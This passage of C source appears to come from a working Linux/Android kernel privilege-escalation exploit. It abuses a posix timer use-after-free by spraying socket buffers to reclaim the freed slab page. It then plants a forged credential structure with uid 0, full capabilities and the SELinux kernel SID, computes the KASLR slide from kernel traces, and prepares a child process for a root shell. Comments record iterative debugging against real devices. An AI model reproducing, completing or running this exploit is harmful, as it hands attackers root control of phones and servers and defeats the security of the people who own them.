            atomic_fetch_add(&g_send_ok, 1);
        else
            atomic_fetch_add(&g_send_err, 1);
        w++;
    }
    /*
     * Phase 2 is the reclaim burst, and its timing is the whole trick.
     *
     * The queues hold a finite amount of payload.  An unprivileged process
     * cannot raise net.core.wmem_max, so the pool keeps only a bounded number
     * of skbs (measured on a boot with Android's 212992 default: successful
     * sends stall around 57k, everything after that is EAGAIN).  Sending flat
     * out therefore spends the entire capacity within a few milliseconds,
     * while the victim slab is freed later, inside the child's exec/exit
     * path.  By then every send fails and nothing of ours is allocating, so
     * the page goes elsewhere: that was the hardware miss, `free_seen=1
     * hit=0` with send errors in the millions.
     *
     * So hold the capacity back.  Wait until the parent has seen page_free
     * for the victim slab, then spend the whole remaining budget at full
     * speed.  The free is the only instant at which the page can be taken,
     * and the parent stops the spray (g_stop_spray) as soon as it proves the
     * reclaim, so a hit ends this early.
     */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    {
        long t0 = now_ms();

        while (!atomic_load(&g_free_seen) && !atomic_load(&g_stop_spray) &&
               now_ms() - t0 < SPRAY_WINDOW_MS)
            usleep(200);
        while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
        {
            int k = a->sock_first + (w % a->sock_count);

            if (send(g_pool[k][0], a->payload, SOCKBUF, MSG_DONTWAIT) > 0)
                atomic_fetch_add(&g_send_ok, 1);
            else
                atomic_fetch_add(&g_send_err, 1);
            w++;
        }
    }
    return NULL;
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    long slab_base = -1;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    pthread_t watch_th;
    struct spray_arg args[SPRAY_THREADS];
    struct reclaim_watch watch;
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    memset(&watch, 0, sizeof(watch));
    /*
     * v19: every descriptor this function opens is closed again on
     * every exit path.  v18 leaked three pipe ends per plant on top
     * of the socket leak, and the run died with EMFILE.
     */
    ready_p[0] = ready_p[1] = -1;
    ack_p[0] = ack_p[1] = -1;
    tid_p[0] = tid_p[1] = -1;
    timer_go[0] = timer_go[1] = -1;
    g_timer_go_w = -1;
    /* stage_write resets the pool per attempt; direct callers arrive with
     * the run-long pool already filled, so this is a no-op there. */
    pool_fill();
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed errno=%d fds=%d nofile=%llu\n", tag,
             errno, count_open_fds(), rlimit_nofile());
        goto out;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed errno=%d\n", tag, errno);
        goto out;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    ready_p[1] = -1;
    close(ack_p[0]);
    ack_p[0] = -1;
    close(tid_p[1]);
    tid_p[1] = -1;
    close(timer_go[0]);
    timer_go[0] = -1;
    g_timer_go_w = timer_go[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        goto out;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        goto out;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < LINEAR_MIN || base > LINEAR_MAX)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            goto out;
        }
        g_base = base;
        /*
         * The linear map is [base, LINEAR_MAX) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < LINEAR_MAX)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        goto out;
    }
    V = kept[VICTIM_IDX];
    vslab = V & SLAB_MASK;
    /*
     * The victim must be a real posix_timers_cache object, i.e. its in-slab
     * offset is a whole number of timer_alloc bytes.  The slab base itself is
     * NOT timer_alloc aligned (31 * 264 = 8184 leaves 8 bytes of tail in an
     * 8K slab), so only the offset may be checked.  A failed check means
     * SLAB_SIZE is the wrong power of two for this kernel: the payload would
     * be sprayed up to half a slab away from the stale node, the erase would
     * find a zeroed node and silently write nothing, and the child would
     * wake with its original uid while the plant still reports success.
     */
    if (((V & SLAB_OFF_MASK) % TIMER_ALLOC) != 0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim offset %#llx is not a multiple of"
             " timer_alloc=%#llx (order=%u size=%#llx): wrong slab geometry"
             " for this kernel\n", tag, V & SLAB_OFF_MASK,
             (unsigned long long)TIMER_ALLOC, SLAB_ORDER,
             (unsigned long long)SLAB_SIZE);
        /* Nothing was written and the trigger was reaped, so a fresh plant
         * is safe; a transient mis-scan clears on the retry. */
        res->retry = 1;
        goto out;
    }
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & SLAB_MASK) == vslab)
            slab_own++;
    /*
     * Prefer the positional slab/page pairing: it does not depend on the
     * voted base, which can pick a neighbouring candidate when a page is
     * reused inside the capture window.  Fall back to the base arithmetic.
     */
    {
        unsigned long long bpfn = 0;

        if (pair_slab_pfn(raw, (size_t)n, etid, vslab, &bpfn))
        {
            logf("[+] plant%d pair pfn=%#llx base_vote=%#llx pair_base=%#llx "
                 "agree=%d\n", tag, bpfn, g_base,
                 vslab - (bpfn << PAGE_SHIFT),
                 (vslab - (bpfn << PAGE_SHIFT)) == g_base);
            pfn = bpfn;
        }
        else
        {
            pfn = (V - g_base) >> PAGE_SHIFT;
            logf("[+] plant%d pair missing; base pfn=%#llx\n", tag, pfn);
        }
    }
    slab_pfn = pfn & ~((1ULL << SLAB_ORDER) - 1);
    g_slide = site0 - STATIC_TIMER_SITE;
    g_timer_site_rt = STATIC_TIMER_SITE + g_slide;
    g_cred_site_rt = CRED_SITE_STATIC + g_slide;
    if (g_selinux_target)
        target = SELINUX_STATE_STATIC + g_slide - 7;

    {
        size_t off = (size_t)((V & SLAB_OFF_MASK) + TIMER_NODE_OFF);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            goto out;
        }
        if (mode == 2)
        {
            unsigned long long page = V & SLAB_MASK;
            size_t cb = off + FAKE_CRED_OFF;   /* fake cred base */
            size_t p = cb;
            unsigned long long *c = (unsigned long long *)(payload + cb);
            size_t blob = 0;
            size_t cand[] = {SLAB_SIZE - 0x100, SLAB_SIZE / 2,
                             SLAB_SIZE - SLAB_SIZE / 4, SLAB_SIZE / 4,
                             0x100, 0x0};
            int fit = 0;

            if (p + CRED_SIZE > SLAB_SIZE)
            {
                logf("[-] plant%d fake cred spills p=%#zx; retryable\n",
                     tag, p);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                goto out;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > SLAB_SIZE)
                    continue;
                if (b + 0x40 <= off || cb + CRED_SIZE <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                goto out;
            }
            /*
             * Fake cred at node+0x18 (see FAKE_CRED_OFF).  The stale node
             * takes rb_erase's left-only path, so:
             *   node[0]    = fake cred address -> *target = fake
             *   node[8]    = 0 (rb_right)
             *   node[0x10] = target (rb_left) -> compared against node
             * The erase then writes `target` at fake+8, and
             * posix_cpu_timers_exit clears node+0x20 == fake+8, so the
             * first uid word ends up zero without any repair write.
             *
             * 6.1 cred (4-byte atomic usage), relative to fake:
             *   +0x00 usage  +0x04 uid    +0x08 gid    +0x0c suid
             *   +0x10 sgid   +0x14 euid   +0x18 egid   +0x1c fsuid
             *   +0x20 fsgid  +0x24 securebits
             *   +0x28..0x50 cap_inh/prm/eff/bset/ambient
             *   +0x78 security +0x80 user +0x88 user_ns +0x90 ucounts
             *   +0x98 group_info
             *
             * 6.6 cred (8-byte usage), relative to fake:
             *   +0x00 usage  +0x08 uid    +0x0c gid    +0x10 suid
             *   +0x14 sgid   +0x18 euid   +0x1c egid   +0x20 fsuid
             *   +0x24 fsgid  +0x28 securebits
             *   +0x30..0x58 cap_inh/prm/eff/bset/ambient
             *   +0x80 security +0x88 user +0x90 user_ns +0x98 ucounts
             *   +0xa0 group_info
             *
             * usage=1 keeps the rb-node parent (pc & ~3) at NULL, so when
             * the exit loop reaches the fake cred as a second tree node,
             * rb_next() stops instead of chasing it as a parent.  It is
             * safe to start at 1: timerqueue_del() self-links the node
             * (node->__rb_parent_color = node) right after rb_erase(), so
             * the final usage is the low 32 bits of the fake address,
             * which is huge, before the child can ever put_cred() it.
             * uid is repaired by the later zero write at fake+CRED_UID_OFF;
             * euid and the caps are never touched by the erase.
             */
            build_payload(payload, off, V + TIMER_NODE_OFF + FAKE_CRED_OFF, target);
            /*
             * usage = 3: the cred must never reach zero, or the
             * exec's put_cred() frees it and kfree()s a pointer that
             * lives inside a sprayed page.  usage = 3 also keeps the low
             * bits of the word at fake+0 clear.
             *
             * c[1] holds the node address.  rb_erase() publishes
             * parent_color through *rb_left and then keeps the node in the
             * tree by pointing the parent slot at rb_left, which
             * overwrites the gid/suid word with the write target.  With
             * that word equal to the node address, rb_next() walks up to
             * the fake cred, sees an empty parent and returns NULL, so
             * posix_cpu_timers_exit() stops right after this erase and
             * never walks into the cred a second time (that second walk
             * would relink the cred and corrupt its uid word).  The exit
             * loop also zeroes node+0x20, which is exactly fake+8, so the
             * polluted gid and suid are cleared right after the erase.
             */
            /*
             * v21: the cred block starts at zero.  6.1's prepare_creds()
             * runs key_get() on session/process/thread/request_key_auth and
             * key_get() dereferences what it is given.  v20 filled the cred
             * field by field and left 0x50..0x78 (jit_keyring and the four
             * keyring pointers) and the rcu union at 0xa0 exactly as the
             * heap payload buffer happened to hold them - that buffer is
             * malloc(SLAB_SIZE), recycled heap, not a zero page.  Those four
             * words were wild pointers, so the child died inside the kernel
             * the moment it forked.  The same memset clears jit_keyring and
             * non_rcu as well.
             */
            memset(payload + cb, 0, CRED_SIZE);
            memset(payload + blob, 0, 0x40);
            c[0] = 0x0000000000000003ULL; /* usage=3, uid=0 */
            c[1] = V + TIMER_NODE_OFF;     /* gid|suid = node addr */
            c[2] = 0; /* sgid|euid */
            c[3] = 0; /* egid|fsuid */
            c[4] = 0; /* fsgid|securebits */
            {
                size_t ci = FAKE_CAPS_OFF / 8;

                if (ci > 5) /* 6.6: clear the securebits word separately */
                    c[5] = 0;
                for (int i = 0; i < 5; i++)
                    c[ci + i] = FULLCAP; /* inh/prm/eff/bset/ambient */
            }
            *(unsigned long long *)(payload + cb + FAKE_SECURITY_OFF) =
                page + blob; /* security */
            *(unsigned long long *)(payload + cb + FAKE_USER_OFF) =
                ROOT_USER_STATIC + g_slide;
            *(unsigned long long *)(payload + cb + FAKE_USER_NS_OFF) =
                INIT_USER_NS_STATIC + g_slide;
            *(unsigned long long *)(payload + cb + FAKE_UCOUNTS_OFF) =
                INIT_UCOUNTS_STATIC + g_slide;
            *(unsigned long long *)(payload + cb + FAKE_GROUPS_OFF) =
                INIT_GROUPS_STATIC + g_slide;
            for (int i = 0; i < 8; i++)
                *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF +
                                  i * 4) = SELINUX_SID_KERNEL;
            /*
             * Keep a copy: the real_cred plant sprays the same page again
             * and a zero filled payload would wipe the fake cred that
             * task->cred already points at.
             */
            memcpy(g_fake_cred_copy, payload + cb, CRED_SIZE);
            g_fake_cred_copy_len = CRED_SIZE;
            memcpy(g_fake_blob_copy, payload + blob, 0x40);
            g_fake_blob_copy_len = 0x40;
            g_fake_cred_addr = page + cb;
            g_fake_blob_addr = page + blob;
            g_fake_cred_valid = 1;
            /*
             * v23: prove the cred that is about to be planted is the one
             * that was designed.  Every field is read back out of the
             * payload that will be sprayed into the page, so a wrong
             * offset or a clobbered word is caught here, in userspace,
             * instead of inside the kernel.
             */
            {
                unsigned long long *u = (unsigned long long *)(payload + cb);
                size_t ci = FAKE_CAPS_OFF / 8;
                int bad = 0;

                logf("[+] plant%d cred: usage=%#llx uid=%u euid=%u "
                     "caps@%#zx=%#llx/%#llx/%#llx/%#llx/%#llx sec=%#llx "
                     "user=%#llx userns=%#llx ucounts=%#llx groups=%#llx\n",
                     tag, u[0],
                     *(const unsigned int *)(payload + cb + CRED_UID_OFF),
                     *(const unsigned int *)(payload + cb + CRED_EUID_OFF),
                     (size_t)FAKE_CAPS_OFF,
                     u[ci + 0], u[ci + 1], u[ci + 2], u[ci + 3], u[ci + 4],
                     *(const unsigned long long *)(payload + cb + FAKE_SECURITY_OFF),
                     *(const unsigned long long *)(payload + cb + FAKE_USER_OFF),
                     *(const unsigned long long *)(payload + cb + FAKE_USER_NS_OFF),
                     *(const unsigned long long *)(payload + cb + FAKE_UCOUNTS_OFF),
                     *(const unsigned long long *)(payload + cb + FAKE_GROUPS_OFF));
                for (int i = 0; i < 5; i++)
                    if (u[ci + i] != FULLCAP)
                        bad = 1;
                if (*(const unsigned long long *)(payload + cb + FAKE_USER_OFF) !=
                    ROOT_USER_STATIC + g_slide)
                    bad = 2;
                if (*(const unsigned long long *)(payload + cb + FAKE_USER_NS_OFF) !=
                    INIT_USER_NS_STATIC + g_slide)
                    bad = 3;
                if (*(const unsigned long long *)(payload + cb + 0x58) ||
                    *(const unsigned long long *)(payload + cb + 0x60) ||
                    *(const unsigned long long *)(payload + cb + 0x68) ||
                    *(const unsigned long long *)(payload + cb + 0x70))
                    bad = 4;
                if (bad)
                {
                    logf("[-] plant%d fake cred self check FAILED (%d)\n",
                         tag, bad);
                    kill(T, SIGKILL);
                    waitpid(T, NULL, 0);
                    free(payload);
                    payload = NULL;
                    res->retry = 1;
                    goto out;
                }
                logf("[+] plant%d fake cred self check OK\n", tag);
            log_sync_now();
            }
            /*
             * v21: print the four keyring words.  They have to be zero - a
             * non-zero word here is a wild pointer and the next fork dies.
             */
            if (CRED_UID_OFF == 4)
                logf("[+] plant%d fake cred keyrings jit=%u session=%#llx "
                     "process=%#llx thread=%#llx auth=%#llx\n",
                     tag,
                     *(const unsigned int *)(payload + cb + 0x50),
                     *(const unsigned long long *)(payload + cb + 0x58),
                     *(const unsigned long long *)(payload + cb + 0x60),
                     *(const unsigned long long *)(payload + cb + 0x68),
                     *(const unsigned long long *)(payload + cb + 0x70));
            logf("[+] plant%d fake cred node=%#zx cb=%#zx blob=%#zx "
                 "sec=%#llx\n", tag, off, cb, blob, page + blob);
        }
        else
        {
            /*
             * The real_cred plant sprays the same page again.  If the page
             * that holds the fake cred comes back from the page allocator,
             * the zero filled payload would wipe it and the child would
             * come up with a NULL user_ns.  Copy the saved bytes back in
             * at the offset that matches their address, before the node
             * fields are written.
             */
            /*
             * v23: build_payload() opens with memset(buf, 0, SOCKBUF), so
             * the restore has to run AFTER it.  In v20..v22 the restore
             * ran first and the memset wiped it again, so any later zero
             * spray left the planted cred half zeroed: uid 0, euid 0 and
             * no capability words at all.  That is exactly what the v22
             * run reported (capget 0/0/0 while PR_CAPBSET_READ still saw
             * a full bounding set).
             */
            build_payload(payload, off, g_write_value, target);
            if (g_fake_cred_valid)
            {
                unsigned long long a2 = V & SLAB_MASK;

                copy_back(payload, a2, g_fake_cred_addr,
                          g_fake_cred_copy, g_fake_cred_copy_len);
                copy_back(payload, a2, g_fake_blob_addr,
                          g_fake_blob_copy, g_fake_blob_copy_len);
            }
        }
        slab_usage("pre-exec");
        logf("[+] plant%d mode=%s V=%#llx node=%#llx fake=%#llx target=%#llx "
             "pfn=%#llx slab=%#llx slide=%#llx recs=%d slab_own=%d "
             "base=%#llx\n",
             tag, mode == 2 ? "fake" : "zero", V, V + TIMER_NODE_OFF,
             mode == 2 ? V + TIMER_NODE_OFF + FAKE_CRED_OFF : 0, target,
             pfn, slab_pfn, g_slide, nrec, slab_own, g_base);
    }

    /*
     * Restart the trace from a clean ring now that V is captured.  The
     * page_free event for slab_pfn is otherwise ambiguous: the page may
     * have been freed by an earlier user shortly before posix_timers_cache
     * allocated it, and that stale event would release phase 2 long before
     * the real free.  From here on, any page_free for this pfn can only be
     * the victim slab being discarded.
     */
    trace_start();
    logf("[+] plant%d trace restarted for pfn=%#llx\n", tag, slab_pfn);

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    atomic_store(&g_free_seen, 0);
    atomic_store(&g_send_ok, 0);
    atomic_store(&g_send_err, 0);
    /*
     * Start the trace drainer here, not after the zombie: wait_zombie() and
     * the PCP slabinfo gate can together take seconds, and the ring cannot
     * hold the whole free -> reclaim sequence for that long.  slab_pfn is
     * already known at this point, so the watcher can grep for it directly.
     */
    watch.raw = raw;
    watch.pfn = slab_pfn;
    watch.start_ms = now_ms();
    atomic_store(&watch.stop, 0);
    atomic_store(&watch.force_free, 0);
    atomic_store(&watch.free_seen, 0);
    atomic_store(&watch.hit, 0);
    pthread_create(&watch_th, NULL, reclaim_watcher, &watch);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    /*
     * Start phase 1 before releasing the target.  The victim slab is freed
     * inside the exec/exit path, so the spray must already be allocating
     * slab-order pages when that happens; releasing it only after the zombie
     * is observed leaves a window where the exec'd image or kernel
     * allocations split/take the page first, which permanently loses the
     * plant.  Phase 2 still starts when the free is seen in the trace.
     */
    if (g_cfg.pcp_free)
        slab_base = slab_active();
    atomic_store(&g_burst, 1);
    if (g_timer_go_w >= 0)
    {
        if (write(g_timer_go_w, "x", 1) != 1)
            logf("[-] timer go failed\n");
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        stop_watch(&watch, watch_th);
        trace_stop();
        logf("[-] plant%d no zombie; holding child\n", tag);
        g_held++;
        goto out;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        stop_watch(&watch, watch_th);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            goto out;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        goto out;
    }
    atomic_store(&g_burst, 1);
    /*
     * Phase 1 starts before the target is released, so an early free is still
     * covered.  For pcp_free kernels the /proc/slabinfo drop IS the free: the
     * page can leave via the PCP lists without an mm_page_free that reaches
     * tracefs.  Publish it to the watcher so phase 2 bursts at the confirmed
     * free instead of waiting 14s for a trace event that may never arrive.
     */
    if (g_cfg.pcp_free)
    {
        long t0 = now_ms();
        long now = slab_base;

        while (slab_base > 0 && now > 0 &&
               now > slab_base - 2000 && now_ms() - t0 < 30000)
        {
            /* 200ms polling added up to seconds of latency before the burst. */
        probe_cred_alloc();
            usleep(20000);
            now = slab_active();
        }
        logf("[+] plant%d pcp reclaim go (slab %ld -> %ld, %ldms)\n",
             tag, slab_base, now, now_ms() - t0);
        atomic_store(&watch.force_free, 1);
    }
    atomic_store(&g_burst2, 1);
    long t1 = now_ms();

    /* The watcher owns the raw fds while it runs; wait for its verdict. */
    while (!atomic_load(&watch.hit) && now_ms() - t1 < 15000)
        usleep(1000);
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    stop_watch(&watch, watch_th);
    trace_stop();
    free_seen = atomic_load(&watch.free_seen);
    int hit = atomic_load(&watch.hit);
    /* One last pass over whatever the rings still hold after tracing stops. */
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0)
            scan_reclaim(raw, (size_t)m, slab_pfn, &free_seen, &hit);
    }
    if (free_seen)
        logf("[+] plant%d free at %ldms send ok=%ld err=%ld\n",
             tag, watch.free_ms, atomic_load(&g_send_ok),
             atomic_load(&g_send_err));
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms send ok=%ld err=%ld\n",
         tag, free_seen, hit, now_ms() - t1,
         atomic_load(&g_send_ok), atomic_load(&g_send_err));
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        g_held++;
        /*
         * Nothing was written and the zombie is held (never reaped), so no
         * state is pinned: a fresh plant with a fresh pool is a clean
         * retry.  Direct callers already loop on !ok; without this flag
         * stage_write would treat the first miss as fatal for the stage.
         */
        res->retry = 1;
        goto out;
    }

    usleep(1000);
    logf("[+] plant%d reaping T=%d node=%#llx mode=%s payload_off=%#zx "
         "target=%#llx\n", tag, T, V + TIMER_NODE_OFF, mode == 2 ? "fake" : "zero",
         (size_t)((V & SLAB_OFF_MASK) + TIMER_NODE_OFF), target);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = mode == 2 ? V + TIMER_NODE_OFF + FAKE_CRED_OFF : V + TIMER_NODE_OFF;
    res->ok = 1;
    if (mode == 2)
    {
        /* The queued fake-cred payloads now hold a live cred's page:
         * this pool is pinned for the life of the process from here on
         * and must never be closed again (closing it would free the
         * page under a live cred).  Every later plant sprays into the
         * other pool. */
        g_pinned = g_pool;
        g_pool = g_spare;
        g_spare = g_pinned;
        g_pool_n = 0;
        logf("[+] fake cred page pinned (pool held)\n");
    }
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
out:
    /*
     * v19: close every pipe end this plant opened.  The parent keeps
     * ready_p[0], ack_p[1] and tid_p[0] for the whole plant; v18 never
     * closed them and leaked three descriptors per attempt.
     */
    if (g_timer_go_w >= 0)
    {
        if (timer_go[1] == g_timer_go_w)
            timer_go[1] = -1;
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }
    if (timer_go[1] >= 0)
        close(timer_go[1]);
    if (timer_go[0] >= 0)
        close(timer_go[0]);
    if (ready_p[0] >= 0)
        close(ready_p[0]);
    if (ready_p[1] >= 0)
        close(ready_p[1]);
    if (ack_p[0] >= 0)
        close(ack_p[0]);
    if (ack_p[1] >= 0)
        close(ack_p[1]);
    if (tid_p[0] >= 0)
        close(tid_p[0]);
    if (tid_p[1] >= 0)
        close(tid_p[1]);
    return;
}

/*
 * Dry run of the whole plant pipeline: capture V, pick the victim index,
 * pair the slab with its page and confirm our spray reclaimed it.  The
 * victim timer was never armed in this mode, so no stale rb_node exists and
 * the child can be reaped normally.  Safe to run without a reboot.
 */
static void run_probe(unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS], kept[NTIMERS];
    unsigned long long site0 = 0, V, vslab, pfn = 0;
    int ready_p[2], ack_p[2], tid_p[2];
    int nkeep = 0, nrec, slab_own = 0;

    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p))
        return;
    pid_t T = fork();
    if (T < 0)
        return;
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = -1;
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        logf("[-] probe trigger never ready\n");
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] probe ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        logf("[-] probe exec tid not received\n");

    long n = read_cpu(g_cpu, raw, 48u << 20);
    trace_stop();
    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (nrec && site0)
    {
        unsigned long long base = plant_base(raw, (size_t)n, etid, ptrs, nrec,
                                             &slab_own, &slab_own);

        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < LINEAR_MAX)
                kept[nkeep++] = ptrs[i];
        logf("[probe] recs=%d site=%#llx slide=%#llx base=%#llx kept=%d\n",
             nrec, site0, site0 - STATIC_TIMER_SITE, base, nkeep);
        {
            int a264 = 0, a256 = 0, a128 = 0;

            for (int i = 0; i < nkeep; i++)
            {
                unsigned long long o = kept[i] & SLAB_OFF_MASK;

                if (o % 264 == 0)
                    a264++;
                if (o % 256 == 0)
                    a256++;
                if (o % 128 == 0)
                    a128++;
            }
            logf("[probe] align mod264=%d mod256=%d mod128=%d of %d\n",
                 a264, a256, a128, nkeep);
        }
        if (nkeep > VICTIM_IDX)
        {
            V = kept[VICTIM_IDX];
            vslab = V & SLAB_MASK;
            logf("[probe] V=%#llx off=%#llx node_off=%#llx fake=%#llx "
                 "mod264=%llu mod256=%llu\n", V, V & SLAB_OFF_MASK,
                 (V & SLAB_OFF_MASK) + TIMER_NODE_OFF, (V & SLAB_OFF_MASK) + TIMER_NODE_OFF + 0x18,
                 (V & SLAB_OFF_MASK) % 264, (V & SLAB_OFF_MASK) % 256);
            if (pair_slab_pfn(raw, (size_t)n, etid, vslab, &pfn))
                logf("[probe] pair pfn=%#llx pair_base=%#llx agree=%d\n",
                     pfn, vslab - (pfn << PAGE_SHIFT),
                     (vslab - (pfn << PAGE_SHIFT)) == base);
            else
                logf("[probe] pair missing\n");
        }
        else
        {
            logf("[-] probe victim index missing (kept=%d)\n", nkeep);
        }
    }
    else
    {
        if (n > 0)
            explain_timer_scan(raw, (size_t)n, etid);
        logf("[-] probe victim not captured (recs=%d)\n", nrec);
    }
    kill(T, SIGKILL);
    waitpid(T, NULL, 0);
    logf("[probe] done; no timer armed, no stale node\n");
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        drain_cred_cache(DRAIN_MAX);
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            if (g_pty_slave >= 0 && g_pty_slave != 9)
            {
                /* fd 9 carries the pty slave into the exec'd child */
                dup2(g_pty_slave, 9);
                close(g_pty_slave);
            }
